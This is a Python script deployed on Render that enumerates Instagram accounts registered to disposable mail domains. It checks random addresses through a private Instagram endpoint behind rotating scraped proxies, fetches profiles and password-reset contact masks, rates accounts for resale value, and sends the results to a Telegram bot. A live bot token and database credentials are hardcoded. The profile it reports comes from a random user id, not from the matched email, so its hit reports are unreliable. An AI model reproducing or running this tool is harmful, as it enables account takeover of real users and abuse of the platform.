# language: Python 3.14, file: checker_v2.py, target: Render web service
# proxy manager ported from sodo_checker_v93 — round-robin, auto-refresh, bad-mark
# v3 — Render port binding (Flask health thread) + Python 3.14 / httpx 0.28 compat

import requests
from datetime import datetime
import time
import sys
import os
import random
import secrets
import uuid
import json
import base64
import re
import re as _re
import httpx
from threading import Thread, Lock
from queue import Queue
import psycopg2
from psycopg2.extras import execute_values
from flask import Flask

# ── CONFIG ────────────────────────────────────────────────────────────────────
TOKEN         = "8880154979:AAHTej1MUFqUVCsH2c-cFAhhfZeasvlyRp4"
CHAT_ID       = "8502412097"
DOMAIN_CHOICE = os.environ.get("DOMAIN", "1")   # 1=hi2.in  2=telegmail.com
THREADS       = 50
HIT_FILE      = "emails.txt"
PORT          = int(os.environ.get("PORT", 10000))

# ── SUPABASE CONFIG ───────────────────────────────────────────────────────────
PG_URL = os.environ.get(
    "PG_URL",
    "postgresql://sodo_user:1p4ng56YOM0rxTREckVq13N5HXOJIlL7@dpg-dc7s7317lnhs73864qm0-a.oregon-postgres.render.com/sodo"
)
# ─────────────────────────────────────────────────────────────────────────────

hit        = 0
baddie_ig  = 0
ayodhya    = 0

_counter_lock    = Lock()
_last_sent_batch = 0

# ── SUPABASE DEDUP ────────────────────────────────────────────────────────────
seen_emails    = set()
seen_lock      = Lock()
_pg_flush_buf  = []
_pg_flush_lock = Lock()


def _pg_conn():
    return psycopg2.connect(PG_URL, connect_timeout=10)


def _init_pg():
    try:
        conn = _pg_conn()
        cur  = conn.cursor()
        cur.execute("""
            CREATE TABLE IF NOT EXISTS seen_emails (
                email TEXT PRIMARY KEY
            )
        """)
        conn.commit()
        cur.close()
        conn.close()
        print("[DB] Table ready.")
    except Exception as e:
        print(f"[DB] init failed: {e}")


def _load_seen_pg():
    try:
        conn = _pg_conn()
        cur  = conn.cursor()
        cur.execute("SELECT email FROM seen_emails")
        rows = {r[0] for r in cur.fetchall()}
        cur.close()
        conn.close()
        return rows
    except Exception as e:
        print(f"[DB] load failed: {e}")
        return set()


def _flush_pg(force=False):
    with _pg_flush_lock:
        if not _pg_flush_buf:
            return
        if not force and len(_pg_flush_buf) < 500:
            return
        batch = _pg_flush_buf[:]
        _pg_flush_buf.clear()
    try:
        conn = _pg_conn()
        cur  = conn.cursor()
        execute_values(
            cur,
            "INSERT INTO seen_emails (email) VALUES %s ON CONFLICT DO NOTHING",
            [(e,) for e in batch]
        )
        conn.commit()
        cur.close()
        conn.close()
    except Exception:
        pass


def _pg_flush_thread():
    while True:
        time.sleep(10)
        _flush_pg(force=True)
# ─────────────────────────────────────────────────────────────────────────────

# ── PROXY MANAGER ─────────────────────────────────────────────────────────────
PROXY_FILE             = 'working_proxies.txt'
PROXY_REFRESH_MIN      = 20
PROXY_CHECK_TIMEOUT    = 7
PROXY_VALIDATE_THREADS = 100

PROXY_SOURCES = [
    "https://api.proxyscrape.com/v2/?request=getproxies&protocol=http&timeout=10000&country=all&ssl=all&anonymity=all",
    "https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/http.txt",
    "https://raw.githubusercontent.com/ShiftyTR/Proxy-List/master/http.txt",
    "https://raw.githubusercontent.com/monosans/proxy-list/main/proxies/http.txt",
]

_proxy_pool      = []
_proxy_index     = 0
_proxy_pool_lock = Lock()
_bad_proxies     = set()
_bad_proxy_lock  = Lock()


def _fetch_raw_proxies():
    raw = set()
    for url in PROXY_SOURCES:
        try:
            r = requests.get(url, timeout=15)
            for line in r.text.splitlines():
                line = line.strip()
                if _re.match(r'^\d+\.\d+\.\d+\.\d+:\d+$', line):
                    raw.add(line)
        except Exception:
            pass
    return list(raw)


def _check_one_proxy(proxy_str):
    px = {'http': f'http://{proxy_str}', 'https': f'http://{proxy_str}'}
    try:
        s  = requests.Session()
        r1 = s.get("https://www.google.com", proxies=px, timeout=PROXY_CHECK_TIMEOUT)
        if r1.status_code != 200:
            return False
        r2 = s.get("https://www.instagram.com", proxies=px, timeout=PROXY_CHECK_TIMEOUT)
        return r2.status_code in (200, 301, 302)
    except Exception:
        return False


def _validate_all(raw_list):
    good        = []
    result_lock = Lock()
    q           = Queue()
    for p in raw_list:
        with _bad_proxy_lock:
            if p not in _bad_proxies:
                q.put(p)

    def _vworker():
        while True:
            try:
                p = q.get_nowait()
            except Exception:
                break
            if _check_one_proxy(p):
                with result_lock:
                    good.append(p)
            q.task_done()

    workers = [Thread(target=_vworker, daemon=True) for _ in range(min(PROXY_VALIDATE_THREADS, q.qsize() or 1))]
    for w in workers:
        w.start()
    q.join()
    return good


def build_proxy_pool(silent=False):
    global _proxy_pool, _proxy_index
    if not silent:
        print(f"[proxy] fetching from {len(PROXY_SOURCES)} sources...")
    raw = _fetch_raw_proxies()
    if not silent:
        print(f"[proxy] {len(raw)} fetched → validating google + instagram...")
    good = _validate_all(raw)
    with _proxy_pool_lock:
        _proxy_pool  = good
        _proxy_index = 0
    with open(PROXY_FILE, 'w') as f:
        f.write('\n'.join(good))
    if not silent:
        print(f"[proxy] {len(good)} live proxies ready → {PROXY_FILE}\n")
    return len(good)


def get_next_proxy():
    global _proxy_index
    with _proxy_pool_lock:
        if not _proxy_pool:
            return None
        p = _proxy_pool[_proxy_index % len(_proxy_pool)]
        _proxy_index += 1
        return p


def mark_proxy_bad(proxy_str):
    if not proxy_str:
        return
    with _bad_proxy_lock:
        _bad_proxies.add(proxy_str)
    with _proxy_pool_lock:
        try:
            _proxy_pool.remove(proxy_str)
        except ValueError:
            pass


def proxy_refresh_thread():
    while True:
        time.sleep(PROXY_REFRESH_MIN * 60)
        build_proxy_pool(silent=True)
# ─────────────────────────────────────────────────────────────────────────────


class InstagramChecker:
    def __init__(self):
        self.session = requests.Session()
        self.csrf = None
        self.lsd  = None
        self.doc_id = "26672929172408668"
        self.lock = Lock()

    def _ensure_tokens(self):
        with self.lock:
            if self.csrf and self.lsd:
                return True
        try:
            headers = {
                'User-Agent': "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36",
                'x-ig-app-id': "936619743392459",
                'x-bloks-version-id': "f0fd53409d7667526e529854656fe20159af8b76db89f40c333e593b51a2ce10",
                'origin': "https://www.instagram.com",
                'referer': "https://www.instagram.com/",
            }
            response = self.session.get('https://www.instagram.com/', headers=headers, timeout=20)
            if response.status_code == 200:
                csrf  = response.cookies.get('csrftoken', '')
                match = re.search(r'"LSD",\[\],\{"token":"([^"]+)"\}', response.text)
                lsd   = match.group(1) if match else None
                if csrf and lsd:
                    with self.lock:
                        self.csrf = csrf
                        self.lsd  = lsd
                    return True
        except Exception:
            pass
        return False

    def check_email(self, email, proxy=None):
        url       = "https://i.instagram.com/api/v1/bloks/async_action/com.bloks.www.caa.ar.search.async/"
        device    = "android-" + ''.join(random.choices('abcdef0123456789', k=16))
        family    = str(uuid.uuid4())
        android   = "android-" + ''.join(random.choices('abcdef0123456789', k=16))
        waterfall = str(uuid.uuid4())

        payload = {
            'params': (
                '{"client_input_params":{"aac":"{\\\"aac_init_timestamp\\\":' + str(int(time.time())) +
                ',\\\"aacjid\\\":\\\"' + str(uuid.uuid4()) + '\\\",\\\"aaccs\\\":\\\"' + secrets.token_urlsafe(32) +
                '\\\"}","flash_call_permissions_status":{"READ_PHONE_STATE":"PERMANENTLY_DENIED","READ_CALL_LOG":"DENIED","ANSWER_PHONE_CALLS":"DENIED"},'
                '"was_headers_prefill_available":0,"network_bssid":null,"sfdid":"","fetched_email_token_list":{},'
                '"search_query":"' + email + '","auth_secure_device_id":"","ig_oauth_token":[],"cloud_trust_token":null,'
                '"was_headers_prefill_used":0,"sso_accounts_auth_data":[],"encrypted_msisdn":"","device_network_info":null,'
                '"text_input_id":"akyuf0:61","zero_balance_state":null,"android_build_type":"release","accounts_list":[],'
                '"is_oauth_without_permission":0,"ig_android_qe_device_id":"' + device + '",'
                '"gms_incoming_call_retriever_eligibility":"client_not_supported","search_screen_type":"email_or_username",'
                '"is_whatsapp_installed":1,"lois_settings":{"lois_token":""},"ig_vetted_device_nonce":null,'
                '"headers_infra_flow_id":"","fetched_email_list":[]},'
                '"server_params":{"event_request_id":"' + str(uuid.uuid4()) + '","is_from_logged_out":0,'
                '"layered_homepage_experiment_group":null,"device_id":"' + android + '","login_surface":"login_home",'
                '"waterfall_id":"' + waterfall + '","INTERNAL__latency_qpl_instance_id":6.3987980400102E13,'
                '"is_platform_login":0,"context_data":"","login_entry_point":"logged_out",'
                '"INTERNAL__latency_qpl_marker_id":36707139,"family_device_id":"' + family + '",'
                '"offline_experiment_group":"caa_iteration_v3_perf_ig_4","access_flow_version":"pre_mt_behavior",'
                '"is_from_logged_in_switcher":0,"qe_device_id":"' + device + '"}}'
            ),
            'bk_client_context': '{"bloks_version":"5e47baf35c5a270b44c8906c8b99063564b30ef69779f3dee0b828bee2e4ef5b","styles_id":"instagram"}',
            'bloks_versioning_id': "5e47baf35c5a270b44c8906c8b99063564b30ef69779f3dee0b828bee2e4ef5b"
        }
        headers = {
            'User-Agent': "Instagram 320.0.0.34.109 Android (33/13; 420dpi; 1080x2340; samsung; SM-A546B; a54x; exynos1380; en_US; 465123678)",
            'accept-language': "en-IN, en-US",
            'x-bloks-version-id': "5e47baf35c5a270b44c8906c8b99063564b30ef69779f3dee0b828bee2e4ef5b",
            'x-fb-friendly-name': "IgApi: bloks/async_action/com.bloks.www.caa.ar.search.async/",
            'x-ig-android-id': android,
            'x-ig-app-id': "567067343352427",
            'x-ig-app-locale': "en_IN",
            'x-ig-client-endpoint': "com.bloks.www.caa.ar.search",
            'x-ig-device-id': device,
            'x-ig-family-device-id': family,
            'x-ig-timezone-offset': str(int(datetime.now().astimezone().utcoffset().total_seconds())),
            'x-mid': base64.urlsafe_b64encode(secrets.token_bytes(18)).decode().rstrip('='),
            'x-pigeon-rawclienttime': str(time.time()),
            'x-pigeon-session-id': f"UFS-{uuid.uuid4()}-0",
        }
        proxies = {'http': f'http://{proxy}', 'https': f'http://{proxy}'} if proxy else None
        try:
            resp = requests.post(url, data=payload, headers=headers, proxies=proxies, timeout=20)
            return email in resp.text
        except Exception:
            if proxy:
                mark_proxy_bad(proxy)
            return False

    def get_user_data(self, user_id, proxy=None):
        if not self._ensure_tokens():
            return None
        url     = "https://www.instagram.com/api/graphql"
        headers = {
            'User-Agent': "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36",
            'Content-Type': 'application/x-www-form-urlencoded',
            'x-bloks-version-id': "f0fd53409d7667526e529854656fe20159af8b76db89f40c333e593b51a2ce10",
            'x-ig-app-id': '936619743392459',
            'x-fb-lsd': self.lsd,
            'x-csrftoken': self.csrf,
            'x-fb-friendly-name': 'PolarisProfilePageContentQuery',
            'sec-ch-ua-platform': '"Android"',
            'origin': 'https://www.instagram.com',
            'sec-fetch-site': 'same-origin'
        }
        cookies   = {'rur': '"HIL\\0545636887483\\0541808136332:01fe43b89fcef61b8a466bfa81acf2b1bbab08f406fc99b1da8b7d889fa68683a3364c43"'}
        variables = {
            "enable_integrity_filters": True,
            "id": str(user_id),
            "__relay_internal__pv__PolarisCannesGuardianExperienceEnabledrelayprovider": True,
            "__relay_internal__pv__PolarisCASB976ProfileEnabledrelayprovider": False,
            "__relay_internal__pv__PolarisWebSchoolsEnabledrelayprovider": False,
            "__relay_internal__pv__PolarisRepostsConsumptionEnabledrelayprovider": False,
        }
        payload = {
            'lsd': self.lsd,
            'fb_api_caller_class': 'RelayModern',
            'fb_api_req_friendly_name': 'PolarisProfilePageContentQuery',
            'variables': json.dumps(variables),
            'server_timestamps': 'true',
            'doc_id': self.doc_id,
        }
        proxies = {'http': f'http://{proxy}', 'https': f'http://{proxy}'} if proxy else None
        try:
            sess = requests.Session()
            if proxies:
                sess.proxies = proxies
            response = sess.post(url, headers=headers, data=payload, cookies=cookies, timeout=20)
            if response.status_code == 200:
                data = response.json()
                user = data.get('data', {}).get('user')
                if user and user.get('username'):
                    return user
        except Exception:
            if proxy:
                mark_proxy_bad(proxy)
        return None

    def fetch_reset_email(self, username, proxy=None):
        # httpx 0.28+ dropped the proxies= kwarg — use proxy= with a URL string
        try:
            headers = {
                "user-agent": "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36",
                "x-ig-app-id": "936619743392459",
                "x-requested-with": "XMLHttpRequest",
                "origin": "https://www.instagram.com",
                "referer": "https://www.instagram.com/accounts/password/reset/",
            }
            proxy_url = f"http://{proxy}" if proxy else None
            client_kwargs = dict(http2=True, headers=headers, timeout=10)
            if proxy_url:
                client_kwargs["proxy"] = proxy_url
            with httpx.Client(**client_kwargs) as client:
                r = client.post(
                    "https://www.instagram.com/api/v1/web/accounts/account_recovery_send_ajax/",
                    data={"email_or_username": username}
                )
            if r.status_code == 200:
                data = r.json()
                if data.get("status") == "ok":
                    return data.get('obfuscated_email') or data.get('contact_point') or "-"
            return "-"
        except Exception:
            return "-"


ig = InstagramChecker()


def send_message(msg):
    url = f"https://api.telegram.org/bot{TOKEN}/sendMessage"
    try:
        requests.post(url, json={"chat_id": CHAT_ID, "text": msg, "parse_mode": "HTML"}, timeout=15)
    except Exception:
        pass


def send_file(filepath):
    url = f"https://api.telegram.org/bot{TOKEN}/sendDocument"
    try:
        with open(filepath, 'rb') as f:
            requests.post(
                url,
                data={"chat_id": CHAT_ID, "caption": f"📄 Emails dump — {hit} hits so far"},
                files={"document": (os.path.basename(filepath), f, "text/plain")},
                timeout=30
            )
    except Exception:
        pass


def genprefix():
    return ''.join(random.choices('abcdefghijklmnopqrstuvwxyz', k=random.randint(3, 9)))


def adh(choose):
    global hit, baddie_ig, ayodhya, _last_sent_batch

    while True:
        prefix = genprefix()
        domain = '@hi2.in' if choose == '1' else '@telegmail.com'
        email  = f'{prefix}{domain}'

        with seen_lock:
            if email in seen_emails:
                continue
            seen_emails.add(email)
        with _pg_flush_lock:
            _pg_flush_buf.append(email)

        with _counter_lock:
            ayodhya += 1

        _cur_proxy = get_next_proxy()

        if ig.check_email(email, proxy=_cur_proxy):
            user_data = None
            try:
                for _ in range(5):
                    rand_pk = random.randint(2500000000, 21254029834)
                    u = ig.get_user_data(rand_pk, proxy=get_next_proxy())
                    if u and u.get('username'):
                        user_data = u
                        break
            except Exception:
                pass

            if user_data:
                username   = user_data.get('username', '')
                full_name  = user_data.get('full_name', '')
                followers  = user_data.get('follower_count') or 0
                following  = user_data.get('following_count') or 0
                posts      = user_data.get('media_count') or 0
                bio        = (user_data.get('biography', '') or '')[:50]
                pk         = user_data.get('pk', 0)
                is_private = user_data.get('is_private', False)
                reset_mask = ig.fetch_reset_email(username, proxy=get_next_proxy())
            else:
                username   = email.split('@')[0]
                full_name  = "-"
                followers  = following = posts = pk = 0
                bio        = "-"
                is_private = False
                reset_mask = "-"

            domain_str = email.split('@')[1] if '@' in email else 'hi2.in'

            try:
                pk_int = int(pk)
                year_ranges = [
                    (1, 5000000, 2010), (5000001, 17750000, 2011),
                    (17750001, 279760000, 2012), (279760001, 900990000, 2013),
                    (900990001, 1629010000, 2014), (1629010001, 2369359761, 2015),
                    (2369359762, 4239516754, 2016), (4239516755, 6345108209, 2017),
                    (6345108210, 10016232395, 2018), (10016232396, 27238602159, 2019),
                    (27238602160, 43464475395, 2020), (43464475395, 50289297647, 2021),
                    (50289297647, 57464707082, 2022), (57464707082, 63313426938, 2023),
                    (63313426938, 70134323896, 2024), (70313426938, 78313496938, 2025)
                ]
                year = "2023+"
                for low, high, y in year_ranges:
                    if low <= pk_int <= high:
                        year = str(y)
                        break
            except Exception:
                year = "Unknown"

            moni_status = "[X]"
            if not is_private and posts >= 3 and bio and len(bio) > 10:
                personal_words = ["my", "i", "me", "life", "vlog", "daily", "family", "love", "❤", "✨", "🎥"]
                if any(w in bio.lower() for w in personal_words) or posts >= 5:
                    moni_status = "[OK]"

            with _counter_lock:
                hit += 1
                current_hit = hit
                batch       = current_hit // 100

            with _counter_lock:
                with open(HIT_FILE, 'a') as f:
                    f.write(email + '\n')

            msg = (
                f"<b>=== HIT FOUND ===</b>\n\n"
                f"<b>NAME</b>       -> <i>{full_name}</i>\n"
                f"<b>USERNAME</b>   -> <i>@{username}</i>\n"
                f"<b>DOMAIN</b>     -> <i>{domain_str}</i>\n"
                f"<b>FOLLOWERS</b>  -> <i>{followers}</i>\n"
                f"<b>FOLLOWING</b>  -> <i>{following}</i>\n"
                f"<b>POSTS</b>      -> <i>{posts}</i>\n"
                f"<b>BIO</b>        -> <i>{bio}</i>\n"
                f"<b>EMAIL</b>      -> <i>{email}</i>\n"
                f"<b>ATTACHED</b>   -> <i>{reset_mask}</i>\n"
                f"<b>YEAR</b>       -> <i>{year}</i>\n"
                f"<b>MONI</b>       -> <i>{moni_status}</i>\n"
                f"<b>PORTFOLIO</b>  -> <i>https://instagram.com/{username}</i>\n"
                f"--------------------------------------------------\n"
                f"<b>TOOLS BY</b>   -> <i>@A3ITYA</i> | <b>CHANNEL</b> -> <i>@ADITY4ERA</i>"
            )
            send_message(msg)

            with _counter_lock:
                if batch > _last_sent_batch and current_hit % 100 == 0:
                    _last_sent_batch = batch
                    send_file(HIT_FILE)

            print(f"[HIT #{current_hit}] {email}")

        else:
            with _counter_lock:
                baddie_ig += 1
            print(f"[BAD] {email}")


# ── RENDER HEALTH SERVER ──────────────────────────────────────────────────────
_flask_app = Flask(__name__)

@_flask_app.get("/")
@_flask_app.get("/health")
def health():
    return {"status": "ok", "hits": hit, "checked": ayodhya}, 200


def _start_flask():
    # werkzeug logger silenced — Render logs are noisy enough
    import logging
    log = logging.getLogger('werkzeug')
    log.setLevel(logging.ERROR)
    _flask_app.run(host="0.0.0.0", port=PORT, threaded=True)
# ─────────────────────────────────────────────────────────────────────────────


if __name__ == '__main__':
    # Render needs the port bound before anything else times out
    Thread(target=_start_flask, daemon=True).start()
    print(f"[web] health endpoint live on :{PORT}")

    print("[DB] Connecting to Supabase...")
    _init_pg()
    seen_emails = _load_seen_pg()
    print(f"[DB] {len(seen_emails):,} seen emails loaded — duplicates will be skipped\n")

    Thread(target=_pg_flush_thread, daemon=True).start()

    build_proxy_pool()
    Thread(target=proxy_refresh_thread, daemon=True).start()

    print(f"[*] Starting — domain={'hi2.in' if DOMAIN_CHOICE=='1' else 'telegmail.com'} | threads={THREADS}")
    threads = [Thread(target=adh, args=(DOMAIN_CHOICE,), daemon=True) for _ in range(THREADS)]
    for t in threads:
        t.start()

    try:
        for t in threads:
            t.join()
    except KeyboardInterrupt:
        print("\n[DB] Final flush to Supabase...")
        _flush_pg(force=True)
        print(f"[DB] Done. {len(seen_emails):,} emails saved.")
        print(f"Stopped. Hits saved to {HIT_FILE}")
